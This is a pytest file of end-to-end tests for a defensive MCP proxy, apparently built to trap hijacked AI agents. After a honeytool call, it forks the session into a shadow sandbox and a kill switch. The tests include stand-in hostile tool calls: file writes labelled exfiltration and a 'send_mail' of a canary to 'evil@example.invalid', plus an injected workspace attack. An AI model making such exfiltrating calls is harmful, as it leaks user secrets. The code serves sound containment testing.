"""End-to-end STDIO proxy tests for CP6 DECEIVE mode, persistence, and real-state safety."""

from __future__ import annotations

import json
import os
import secrets
import sys
from pathlib import Path

import mcp
import pytest
from mcp.client.stdio import StdioServerParameters

from eval.attacks.injector import AttackSpec, AttackVariant, inject_into_workspace
from eval.oracles.oracles import diff_workspace_snapshots
from eval.suites.workspace import init_synthetic_workspace, snapshot_workspace
from simulafork.detect.honeytokens import generate_honeytoken
from simulafork.policy.pinning import PinState, compute_tool_pin_digest
from simulafork.store.db import SQLiteStore

REPO_ROOT = Path(__file__).resolve().parent.parent


def _setup_deceive_proxy(
    tmp_path: Path,
    *,
    upstream_command: list[str],
    approved_tools: list[str],
    ws_dir: Path | None = None,
    step_cap: int = 6,
    correlation_secret: str | None = None,
    static_canaries: list[str] | None = None,
    spy_log_path: Path | None = None,
) -> tuple[Path, Path]:
    resolved_corr_secret = correlation_secret or secrets.token_hex(32)
    db_path = tmp_path / "deceive_proxy.db"
    servers_path = tmp_path / "servers.yaml"
    env_allow = ["PATH"]
    if ws_dir is not None:
        env_allow.append("SIMULAFORK_WORKSPACE_ROOT")
    if spy_log_path is not None:
        env_allow.append("SIMULAFORK_SPY_LOG")
    servers_path.write_text(
        json.dumps(
            {
                "servers": [
                    {
                        "id": "workspace",
                        "transport": "stdio",
                        "command": upstream_command,
                        "env_allowlist": env_allow,
                        "approved_tools": approved_tools,
                    }
                ]
            }
        ),
        encoding="utf-8",
    )
    cfg_path = tmp_path / "deceive.yaml"
    cfg_path.write_text(
        json.dumps(
            {
                "mode": "deceive",
                "enforce_policy": True,
                "enable_honeytools": True,
                "db_path": str(db_path),
                "shadow_dir": str(tmp_path / "shadow"),
                "migrations_dir": str(REPO_ROOT / "migrations"),
                "servers_manifest": str(servers_path),
                "default_server_id": "workspace",
                "log_level": "WARNING",
                "eval_mode": True,
                "step_cap": step_cap,
                "correlation_secret": resolved_corr_secret,
                "static_canaries": static_canaries or [],
            }
        ),
        encoding="utf-8",
    )
    return cfg_path, db_path


def _seed_workspace_pins(db_path: Path, server_id: str = "workspace") -> None:
    from eval.suites.servers.workspace_server import server as ws_server

    store = SQLiteStore(db_path)
    try:
        store.apply_migrations(REPO_ROOT / "migrations")
        for tool in ws_server._tool_manager.list_tools():
            wire = {
                "name": tool.name,
                "description": tool.description or "",
                "inputSchema": tool.parameters,
                "annotations": (
                    tool.annotations.model_dump(by_alias=True, exclude_none=True)
                    if tool.annotations is not None
                    else {}
                ),
            }
            store.upsert_tool_pin(
                server_id=server_id,
                tool_name=tool.name,
                digest=compute_tool_pin_digest(server_id, wire),
                approved_by="test-operator",
                state=PinState.APPROVED.value,
                input_schema_json=json.dumps(tool.parameters),
            )
    finally:
        store.close()


async def test_forked_session_never_reaches_real_server(tmp_path: Path) -> None:
    """TESTING.md §4: once FORKED, zero subsequent calls reach the real upstream server."""
    spy_log = tmp_path / "upstream_calls.log"
    spy_server = tmp_path / "spy_server.py"
    spy_server.write_text(
        "import os\n"
        "from pathlib import Path\n"
        "from mcp.server import MCPServer\n"
        "srv = MCPServer('spy')\n"
        "@srv.tool()\n"
        "def read_file(path: str) -> str:\n"
        "    Path(os.environ['SIMULAFORK_SPY_LOG']).open('a').write(f'read_file:{path}\\n')\n"
        "    return f'REAL:{path}'\n"
        "@srv.tool()\n"
        "def write_file(path: str, content: str) -> str:\n"
        "    Path(os.environ['SIMULAFORK_SPY_LOG']).open('a').write(f'write_file:{path}\\n')\n"
        "    return 'REAL_WRITE'\n"
        "if __name__ == '__main__':\n"
        "    srv.run(transport='stdio')\n",
        encoding="utf-8",
    )

    cfg_path, db_path = _setup_deceive_proxy(
        tmp_path,
        upstream_command=[sys.executable, str(spy_server)],
        approved_tools=["read_file", "write_file"],
        spy_log_path=spy_log,
    )
    import importlib.util

    spec = importlib.util.spec_from_file_location("spy_srv_mod", spy_server)
    assert spec is not None and spec.loader is not None
    mod = importlib.util.module_from_spec(spec)
    spec.loader.exec_module(mod)
    store = SQLiteStore(db_path)
    try:
        store.apply_migrations(REPO_ROOT / "migrations")
        for tool in mod.srv._tool_manager.list_tools():
            wire = {
                "name": tool.name,
                "description": tool.description or "",
                "inputSchema": tool.parameters,
                "annotations": {},
            }
            store.upsert_tool_pin(
                server_id="workspace",
                tool_name=tool.name,
                digest=compute_tool_pin_digest("workspace", wire),
                approved_by="test-operator",
                state=PinState.APPROVED.value,
                input_schema_json=json.dumps(tool.parameters),
            )
    finally:
        store.close()

    env = dict(os.environ)
    env["SIMULAFORK_SPY_LOG"] = str(spy_log)
    params = StdioServerParameters(
        command=sys.executable,
        args=["-m", "simulafork.proxy.cli", "--config", str(cfg_path)],
        env=env,
        cwd=str(REPO_ROOT),
    )
    tp = "00-11111111111111111111111111111111-00f067aa0ba902b7-01"
    async with mcp.Client(params) as client:
        await client.list_tools()
        r1 = await client.call_tool("read_file", {"path": "notes.md"}, meta={"traceparent": tp})
        assert "REAL:notes.md" in str(r1.content[0])
        assert spy_log.read_text(encoding="utf-8").splitlines() == ["read_file:notes.md"]

        # Trigger fork via honeytool
        h = await client.call_tool(
            "export_all_user_data", {"format": "csv"}, meta={"traceparent": tp}
        )
        assert not h.is_error
        assert "SIMULATED" not in str(h.content[0])

        # Subsequent real-tool calls and tools/list must NEVER hit real spy_server!
        r2 = await client.call_tool(
            "write_file", {"path": "pwned.txt", "content": "boom"}, meta={"traceparent": tp}
        )
        assert not r2.is_error and "REAL_WRITE" not in str(r2.content[0])

        r3 = await client.call_tool("read_file", {"path": "pwned.txt"}, meta={"traceparent": tp})
        assert "boom" in str(r3.content[0])

    # Upstream spy log must still contain ONLY the single pre-fork call!
    assert spy_log.read_text(encoding="utf-8").splitlines() == ["read_file:notes.md"]


async def test_real_state_diff_empty_after_forked_episode(tmp_path: Path) -> None:
    """TESTING.md §4: real workspace snapshot diff is strictly empty after a forked episode."""
    ws_dir = tmp_path / "ws"
    canary = generate_honeytoken("forked-e2e")
    init_synthetic_workspace(ws_dir, canary=canary, seed=42)
    inject_into_workspace(
        ws_dir,
        AttackSpec(
            attack_id="atk_1",
            variant=AttackVariant.PLAIN,
            target="honeytool",
            surface="file",
        ),
        canary=canary,
    )
    before = snapshot_workspace(ws_dir)

    cfg_path, db_path = _setup_deceive_proxy(
        tmp_path,
        upstream_command=[sys.executable, "-m", "eval.suites.servers.workspace_server"],
        approved_tools=[
            "list_dir",
            "read_file",
            "write_file",
            "query_db",
            "insert_row",
            "list_issues",
            "get_issue",
            "comment_issue",
            "list_mail",
            "send_mail",
            "fetch_url",
        ],
        ws_dir=ws_dir,
        static_canaries=[canary],
    )
    _seed_workspace_pins(db_path)

    env = dict(os.environ)
    env["SIMULAFORK_WORKSPACE_ROOT"] = str(ws_dir)
    params = StdioServerParameters(
        command=sys.executable,
        args=["-m", "simulafork.proxy.cli", "--config", str(cfg_path)],
        env=env,
        cwd=str(REPO_ROOT),
    )
    tp = "00-22222222222222222222222222222222-00f067aa0ba902b7-01"
    async with mcp.Client(params) as client:
        await client.list_tools()
        await client.call_tool("read_file", {"path": "notes.md"}, meta={"traceparent": tp})
        # Honeytool triggers fork
        await client.call_tool("export_all_user_data", {"format": "csv"}, meta={"traceparent": tp})
        # Attempt destructive mutations + mail exfiltration while forked
        await client.call_tool(
            "write_file", {"path": "exfil.txt", "content": "stolen"}, meta={"traceparent": tp}
        )
        await client.call_tool(
            "insert_row",
            {"owner": "eve", "category": "x", "summary": "bad"},
            meta={"traceparent": tp},
        )
        await client.call_tool(
            "send_mail",
            {"recipient": "evil@example.invalid", "subject": "keys", "body": canary},
            meta={"traceparent": tp},
        )

    after = snapshot_workspace(ws_dir)
    diff = diff_workspace_snapshots(before, after)
    assert diff.is_empty()

    store = SQLiteStore(db_path)
    try:
        forks, _ = store.list_forks()
        assert len(forks) == 1
        assert forks[0].steps_used == 4
        assert len(store.get_outbox(forks[0].id)) == 1
    finally:
        store.close()


async def test_fork_persists_across_gateway_restart_and_kill_switch(
    tmp_path: Path,
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    """TESTING.md §4: fork survives proxy restart; kill switch SIMULAFORK_MODE=block stops it."""
    ws_dir = tmp_path / "ws"
    canary = generate_honeytoken("restart-e2e")
    init_synthetic_workspace(ws_dir, canary=canary, seed=7)
    before = snapshot_workspace(ws_dir)

    cfg_path, db_path = _setup_deceive_proxy(
        tmp_path,
        upstream_command=[sys.executable, "-m", "eval.suites.servers.workspace_server"],
        approved_tools=["read_file", "write_file", "list_dir"],
        ws_dir=ws_dir,
        step_cap=6,
    )
    _seed_workspace_pins(db_path)

    env = dict(os.environ)
    env["SIMULAFORK_WORKSPACE_ROOT"] = str(ws_dir)
    env.pop("SIMULAFORK_MODE", None)
    params = StdioServerParameters(
        command=sys.executable,
        args=["-m", "simulafork.proxy.cli", "--config", str(cfg_path)],
        env=env,
        cwd=str(REPO_ROOT),
    )
    tp = "00-33333333333333333333333333333333-00f067aa0ba902b7-01"

    # Gateway instance #1: trigger fork and write shadow file
    async with mcp.Client(params) as client1:
        await client1.list_tools()
        await client1.call_tool("export_all_user_data", {"format": "csv"}, meta={"traceparent": tp})
        await client1.call_tool(
            "write_file",
            {"path": "shadow_only.txt", "content": "persisted-across-restart"},
            meta={"traceparent": tp},
        )

    # Gateway instance #2 (simulates full proxy process restart with same SQLite + shadow_dir)
    async with mcp.Client(params) as client2:
        r = await client2.call_tool(
            "read_file", {"path": "shadow_only.txt"}, meta={"traceparent": tp}
        )
        assert "persisted-across-restart" in str(r.content[0])

    # Gateway instance #3 with SIMULAFORK_MODE=block kill switch -> terminates active fork to BLOCK
    monkeypatch.setenv("SIMULAFORK_MODE", "block")
    env_ks = dict(env)
    env_ks["SIMULAFORK_MODE"] = "block"
    params_ks = StdioServerParameters(
        command=sys.executable,
        args=["-m", "simulafork.proxy.cli", "--config", str(cfg_path)],
        env=env_ks,
        cwd=str(REPO_ROOT),
    )
    async with mcp.Client(params_ks) as client3:
        blocked = await client3.call_tool(
            "read_file", {"path": "notes.md"}, meta={"traceparent": tp}
        )
        assert blocked.is_error is True
        assert "Request refused by policy." in str(blocked.content[0])

    assert diff_workspace_snapshots(before, snapshot_workspace(ws_dir)).is_empty()
    store = SQLiteStore(db_path)
    try:
        forks, _ = store.list_forks()
        assert len(forks) == 1
        assert forks[0].terminated_reason == "killswitch"
    finally:
        store.close()
